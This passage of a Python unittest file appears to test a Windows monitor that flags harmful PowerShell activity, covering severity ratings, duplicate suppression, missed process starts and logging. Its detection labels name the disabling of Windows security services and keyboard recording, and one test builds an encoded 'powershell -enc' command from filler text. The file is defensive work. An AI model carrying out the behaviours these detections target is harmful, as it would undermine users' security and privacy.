    def test_a_program_that_has_ended_and_was_never_seen(self):
        self.found()
        self.assertEqual(self.shown[0][1], 'PowerShell ran code that stops or disables a security service of Windows')

    def test_a_number_that_windows_gave_to_a_later_program(self):
        self.live[4242] = facts(born=PL.EPOCH + int(2000 * 1e7), path='C:\\x\\later.exe', name='later.exe')
        self.ran()
        self.found(when=1000.0)
        self.assertIn('powershell.exe ran', self.shown[0][1])

    def test_what_the_command_said_already_is_not_told_twice(self):
        p = facts(cmd=f'powershell -Command "{HARM}"', ppid=9, born=self.born)
        self.m.note_ran(p, {9: self.node})
        self.m.judge_command(p, {9: self.node})
        self.found()
        self.assertEqual(len(self.shown), 1)
        self.found(plain(BAD['records the keyboard']))                 # something else is
        self.assertEqual(len(self.shown), 2)

    def test_the_same_reason_of_another_program_is_told(self):
        self.ran()
        self.ran(pid=77)
        self.found()
        self.found(pid=77, text=HARM + ' ')
        self.assertEqual(len(self.shown), 2)

    def test_a_medium_one_is_told_once_a_day(self):
        for i in range(5):
            self.ran(pid=100 + i)
            self.found(LOOSE, pid=100 + i)
            self.m.tell_waiting()
        self.assertEqual((len(self.shown), len(self.popups)), (1, 1))

    def test_a_made_up_file_name_does_not_help(self):
        self.ran()
        self.found(path='C:\\Windows\\System32\\made-up.ps1')
        self.assertEqual(self.shown[0][0], 'high')
        self.assertIn('a program can make that up', self.shown[0][2])

    def start(self, cmd, pid=4242, host='ConsoleHost'):
        self.m.started_at = 900.0
        self.m.judge_engine(PL.Start(1, 1000.0, pid, host, cmd))

    def test_a_start_that_was_missed_is_rated(self):
        self.start(f'"{V.powershell_exe()}" -Command "{HARM}"')
        self.assertEqual([x[0] for x in self.shown], ['high'])
        self.assertEqual([p['cwd'] if 'cwd' in p else '' for p in self.m.script_starts], [''])

    def test_a_start_that_was_seen_is_not_rated_again(self):
        cmd = f'"C:\\x\\powershell.exe"   -Command "{HARM}"'
        self.ran(cmd=cmd)
        self.live[4242] = facts(born=self.born, cmd=cmd)
        self.start(' '.join(cmd.replace('"', '').split()))              # so it stands in the log
        self.assertEqual(self.shown, [])

    def test_a_missed_start_that_nobody_can_judge_is_no_popup(self):
        self.start('powershell -enc ' + base64.b64encode((FILL * 60).encode('utf-16-le')).decode())
        self.assertEqual(self.shown, [])

    def test_another_program_with_powershell_in_it(self):
        self.start(f'C:\\x\\host.exe "{HARM}"', host='Some Host')
        self.assertEqual(self.shown, [])

    def test_code_that_was_not_checked_is_written_down_once(self):
        self.m.code = c = P.CodeWatch(lambda: True, threading.Event())
        c.missed = 3
        with mock.patch.object(P, 'log_event') as log:
            self.m.judge_code()
            c.missed = 4
            self.m.judge_code()
        self.assertEqual(log.call_count, 1)
        self.assertIn('3 pieces', log.call_args[0][1])

    def test_the_monitor_starts_the_reader_and_the_status_tells_when_it_fails(self):
        self.m.code = mock.Mock(error='OSError: x', started=[], found=[], files=[], missed=0, take=lambda r, most=None: [])
        self.m.code.backlog.dropped = {}
        with mock.patch.object(S, 'list_processes', return_value={}), self.assertRaisesRegex(P.PartlyWorking, 'OSError: x'):
            self.m.poll_processes()


if __name__ == '__main__':
    unittest.main()
